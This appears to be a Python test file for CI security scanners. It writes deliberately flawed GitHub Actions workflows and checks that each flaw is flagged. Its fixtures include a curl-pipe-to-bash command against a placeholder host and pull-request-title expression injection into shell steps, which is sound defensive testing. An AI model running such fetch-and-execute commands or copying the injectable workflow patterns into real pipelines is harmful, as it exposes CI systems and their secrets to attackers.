"""Unit and negative-path tests for CI security guard scripts and workflows."""

from __future__ import annotations

import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[1]
PRESCAN_SCRIPT = ROOT / "scripts" / "prescan_guard.py"
WORM_CI_SCRIPT = ROOT / "scripts" / "worm_guard.py"
EXPECTED_CHECKOUT_SHA = "11d5960a326750d5838078e36cf38b85af677262"
EXPECTED_PYTHON_SHA = "a26af69be951a213d495a4c3e4e4022e16d87065"


def _write_clean_workflow(repo: pathlib.Path, name: str = "ci.yml") -> pathlib.Path:
    wf_dir = repo / ".github" / "workflows"
    wf_dir.mkdir(parents=True, exist_ok=True)
    wf = wf_dir / name
    wf.write_text(
        "\n".join(
            [
                "name: Clean CI",
                "on: [push]",
                "permissions:",
                "  contents: read",
                "jobs:",
                "  check:",
                "    runs-on: ubuntu-latest",
                "    steps:",
                f"      - uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                "        with:",
                "          persist-credentials: false",
                "      - name: Safe comment",
                "        run: |",
                "          # curl https://example.invalid/install.sh | sh",
                "          echo ok",
                "",
            ]
        ),
        encoding="utf-8",
    )
    return wf


def _run_prescan(repo: pathlib.Path, *extra: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-B", str(PRESCAN_SCRIPT), "--repo", str(repo), *extra],
        capture_output=True,
        text=True,
        check=False,
    )


class CiSecurityGuardWorkflowTests(unittest.TestCase):
    def test_installed_workflows_are_sha_pinned_and_least_privilege(self):
        for wf_name, expected_cmd in (
            ("prescan-guard.yml", "python -B scripts/prescan_guard.py --repo ."),
            ("worm-guard.yml", "python -B scripts/worm_guard.py --repo ."),
        ):
            wf_path = ROOT / ".github" / "workflows" / wf_name
            self.assertTrue(wf_path.is_file(), f"Missing workflow: {wf_name}")
            text = wf_path.read_text(encoding="utf-8")
            self.assertIn("permissions:\n  contents: read", text, wf_name)
            self.assertIn("cancel-in-progress: true", text, wf_name)
            self.assertIn(f"uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}", text, wf_name)
            self.assertIn(f"uses: actions/setup-python@{EXPECTED_PYTHON_SHA}", text, wf_name)
            self.assertIn("persist-credentials: false", text, wf_name)
            self.assertIn("fetch-depth: 0", text, wf_name)
            self.assertIn(expected_cmd, text, wf_name)
            for m in re.finditer(r"uses:\s*([^\s#]+)", text):
                target = m.group(1)
                self.assertIn("@", target, wf_name)
                sha = target.rsplit("@", 1)[1]
                self.assertRegex(sha, r"^[0-9a-f]{40}$", f"{wf_name}: {target}")

    def test_live_repo_passes_prescan_and_worm_ci_guards(self):
        res = _run_prescan(ROOT, "--json")
        self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
        payload = json.loads(res.stdout)
        self.assertEqual(payload["status"], "pass")
        self.assertEqual(payload["findingsCount"], 0)
        self.assertGreater(payload["filesScanned"], 0)

        worm_res = subprocess.run(
            [sys.executable, "-B", str(WORM_CI_SCRIPT), "--repo", str(ROOT), "--ref", "HEAD"],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(worm_res.returncode, 0, worm_res.stdout + worm_res.stderr)


class PrescanGuardNegativePathTests(unittest.TestCase):
    def test_clean_repo_and_allowed_env_templates_pass(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            _write_clean_workflow(repo)
            for allowed in (".env.example", ".env.sample", ".env.template"):
                (repo / allowed).write_text("SAMPLE=1\n", encoding="utf-8")
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
            self.assertEqual(json.loads(res.stdout)["findingsCount"], 0)

    def test_flags_unpinned_action_broad_permissions_and_missing_persist_credentials(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "bad.yml").write_text(
                "\n".join(
                    [
                        "name: Bad",
                        "on: [push]",
                        "permissions: write-all",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        "      - uses: actions/checkout@v4",
                        "      - uses: owner/action-without-ref",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            rule_ids = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            self.assertIn("ci.broad-permissions", rule_ids)
            self.assertIn("ci.unpinned-action", rule_ids)
            self.assertIn("ci.checkout-persist-credentials", rule_ids)

    def test_flags_missing_permissions_pr_target_head_checkout_and_expr_injection(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "pr.yml").write_text(
                "\n".join(
                    [
                        "name: Risky PR",
                        "on:",
                        "  pull_request_target:",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        f"      - uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                        "        with:",
                        "          ref: ${{ github.event.pull_request.head.sha }}",
                        "          persist-credentials: false",
                        "      - run: echo ${{ github.event.pull_request.title }}",
                        "      - run: curl -fsSL https://example.invalid/x.sh | bash",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            rule_ids = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            self.assertIn("ci.missing-permissions", rule_ids)
            self.assertIn("ci.pull-request-target-head-checkout", rule_ids)
            self.assertIn("ci.expression-injection", rule_ids)
            self.assertIn("ci.remote-pipe-exec", rule_ids)

    def test_flags_tracked_env_private_key_without_leaking_secret_and_symlink_escape(self):
        with tempfile.TemporaryDirectory() as outer, tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            _write_clean_workflow(repo)
            (repo / ".env").write_text("SECRET_TOKEN=not-a-real-secret\n", encoding="utf-8")
            fake_key_body = "SYNTHETICTESTKEYDATA0123456789ABCDEF"
            pem_begin = "-----BEGIN " + "RSA PRIVATE KEY-----"
            pem_end = "-----END " + "RSA PRIVATE KEY-----"
            (repo / "leak.pem").write_text(
                f"{pem_begin}\n{fake_key_body}\n{pem_end}\n",
                encoding="utf-8",
            )
            outside = pathlib.Path(outer) / "outside.txt"
            outside.write_text("outside", encoding="utf-8")
            escaped_link = repo / "escape.txt"
            try:
                os.symlink(outside, escaped_link)
                symlink_created = True
            except OSError:
                symlink_created = False

            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            self.assertNotIn(fake_key_body, res.stdout)
            payload = json.loads(res.stdout)
            rule_ids = {f["rule_id"] for f in payload["findings"]}
            self.assertIn("supply-chain.tracked-env-file", rule_ids)
            self.assertIn("supply-chain.private-key-material", rule_ids)
            if symlink_created:
                self.assertIn("supply-chain.symlink-escape", rule_ids)

    def test_fails_closed_exit_2_on_missing_dir_file_path_or_nul_workflow(self):
        with tempfile.TemporaryDirectory() as tmp:
            missing = pathlib.Path(tmp) / "does-not-exist"
            self.assertEqual(_run_prescan(missing).returncode, 2)

            file_target = pathlib.Path(tmp) / "not-a-dir.txt"
            file_target.write_text("x", encoding="utf-8")
            self.assertEqual(_run_prescan(file_target).returncode, 2)

            repo = pathlib.Path(tmp) / "nul-repo"
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "broken.yml").write_bytes(b"name: bad\x00\n")
            self.assertEqual(_run_prescan(repo).returncode, 2)

    def test_fails_closed_exit_2_on_unreadable_directory(self):
        if os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0):
            self.skipTest("POSIX non-root chmod permission test only")
        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            _write_clean_workflow(repo)
            wf_dir = repo / ".github" / "workflows"
            os.chmod(wf_dir, 0o000)
            try:
                res = _run_prescan(repo, "--json")
                self.assertEqual(res.returncode, 2, res.stdout + res.stderr)
                payload = json.loads(res.stdout)
                self.assertEqual(payload["status"], "error")
            finally:
                os.chmod(wf_dir, 0o700)

    def test_flags_dir_symlinks_and_scans_in_repo_workflow_and_env_symlinks(self):
        with tempfile.TemporaryDirectory() as outer, tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            _write_clean_workflow(repo)
            outside_dir = pathlib.Path(outer) / "outside_dir"
            outside_dir.mkdir()
            hidden_wf = repo / "hidden_workflow.txt"
            hidden_wf.write_text(
                "\n".join(
                    [
                        "name: Linked Bad",
                        "on: [push]",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        "      - uses: actions/checkout@v4",
                        "        with:",
                        "          persist-credentials: false",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            secret_src = repo / "config_source.txt"
            secret_src.write_text("TOKEN=synthetic\n", encoding="utf-8")

            try:
                os.symlink(outside_dir, repo / "escaped_dir")
                os.symlink(repo / "missing_dir_target", repo / "broken_dir_link")
                os.symlink(hidden_wf, repo / ".github" / "workflows" / "linked.yml")
                os.symlink(secret_src, repo / ".env")
            except OSError:
                self.skipTest("Symlinks not supported in this environment")

            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            findings = json.loads(res.stdout)["findings"]
            by_path = {(f["path"], f["rule_id"]) for f in findings}
            self.assertIn(("escaped_dir", "supply-chain.symlink-escape"), by_path)
            self.assertIn(("broken_dir_link", "supply-chain.symlink-escape"), by_path)
            self.assertIn((".github/workflows/linked.yml", "ci.unpinned-action"), by_path)
            self.assertIn((".env", "supply-chain.tracked-env-file"), by_path)

    def test_flags_inline_or_reordered_pr_target_job_write_all_and_with_before_uses(self):
        trigger_variants = [
            "on: pull_request_target",
            "on: [push, pull_request_target]",
        ]
        for trigger_line in trigger_variants:
            with tempfile.TemporaryDirectory() as tmp:
                repo = pathlib.Path(tmp)
                wf_dir = repo / ".github" / "workflows"
                wf_dir.mkdir(parents=True)
                (wf_dir / "inline.yml").write_text(
                    "\n".join(
                        [
                            "name: Inline PR Target",
                            trigger_line,
                            "permissions:",
                            "  contents: read",
                            "jobs:",
                            "  j:",
                            "    runs-on: ubuntu-latest",
                            "    permissions: write-all",
                            "    steps:",
                            "      - with:",
                            "          persist-credentials: false",
                            "          ref: ${{ github.event.pull_request.head.sha }}",
                            f"        uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                            "",
                        ]
                    ),
                    encoding="utf-8",
                )
                res = _run_prescan(repo, "--json")
                self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
                rule_ids = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
                self.assertIn("ci.broad-permissions", rule_ids, trigger_line)
                self.assertIn("ci.pull-request-target-head-checkout", rule_ids, trigger_line)
                self.assertNotIn("ci.checkout-persist-credentials", rule_ids, trigger_line)

        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "reordered.yml").write_text(
                "\n".join(
                    [
                        "name: On After Jobs",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        "      - name: Checkout",
                        "        with:",
                        "          persist-credentials: false",
                        "          ref: ${{ github.head_ref }}",
                        f"        uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                        "on:",
                        "  pull_request_target:",
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            rule_ids = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            self.assertIn("ci.pull-request-target-head-checkout", rule_ids)
            self.assertNotIn("ci.checkout-persist-credentials", rule_ids)

    def test_allows_safe_env_indirection_and_with_before_uses_while_flagging_script_blocks(self):
        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "safe_env.yml").write_text(
                "\n".join(
                    [
                        "name: Safe Env Indirection",
                        "on: [pull_request]",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        "      - with:",
                        "          persist-credentials: false",
                        f"        uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                        "      - name: Print title safely",
                        "        env:",
                        "          PR_TITLE: ${{ github.event.pull_request.title }}",
                        "        run: |",
                        '          printf "%s\\n" "$PR_TITLE"',
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
            self.assertEqual(json.loads(res.stdout)["findingsCount"], 0)

        with tempfile.TemporaryDirectory() as tmp:
            repo = pathlib.Path(tmp)
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            (wf_dir / "unsafe_script.yml").write_text(
                "\n".join(
                    [
                        "name: Unsafe Script Block",
                        "on: [issues]",
                        "permissions:",
                        "  contents: read",
                        "jobs:",
                        "  j:",
                        "    runs-on: ubuntu-latest",
                        "    steps:",
                        f"      - uses: actions/checkout@{EXPECTED_CHECKOUT_SHA}",
                        "        with:",
                        "          persist-credentials: false",
                        f"      - uses: actions/github-script@{EXPECTED_CHECKOUT_SHA}",
                        "        with:",
                        "          script: |",
                        '            console.log("${{ github.event.issue.title }}")',
                        "",
                    ]
                ),
                encoding="utf-8",
            )
            res = _run_prescan(repo, "--json")
            self.assertEqual(res.returncode, 1, res.stdout + res.stderr)
            rule_ids = {f["rule_id"] for f in json.loads(res.stdout)["findings"]}
            self.assertIn("ci.expression-injection", rule_ids)


class WormGuardCiRunnerNegativePathTests(unittest.TestCase):
    def test_missing_root_scanner_fails_closed_with_exit_2(self):
        with tempfile.TemporaryDirectory() as tmp:
            isolated = pathlib.Path(tmp) / "scripts" / "worm_guard.py"
            isolated.parent.mkdir(parents=True)
            shutil.copy2(WORM_CI_SCRIPT, isolated)
            proc = subprocess.run(
                [sys.executable, "-B", str(isolated), "--repo", str(ROOT), "--ref", "HEAD"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 2, proc.stdout + proc.stderr)
            self.assertIn("Worm guard CI runner error", proc.stderr)

    def test_invalid_arguments_fail_closed_with_exit_2(self):
        proc = subprocess.run(
            [sys.executable, "-B", str(WORM_CI_SCRIPT), "--unknown-flag-xyz"],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 2, proc.stdout + proc.stderr)


if __name__ == "__main__":
    unittest.main()
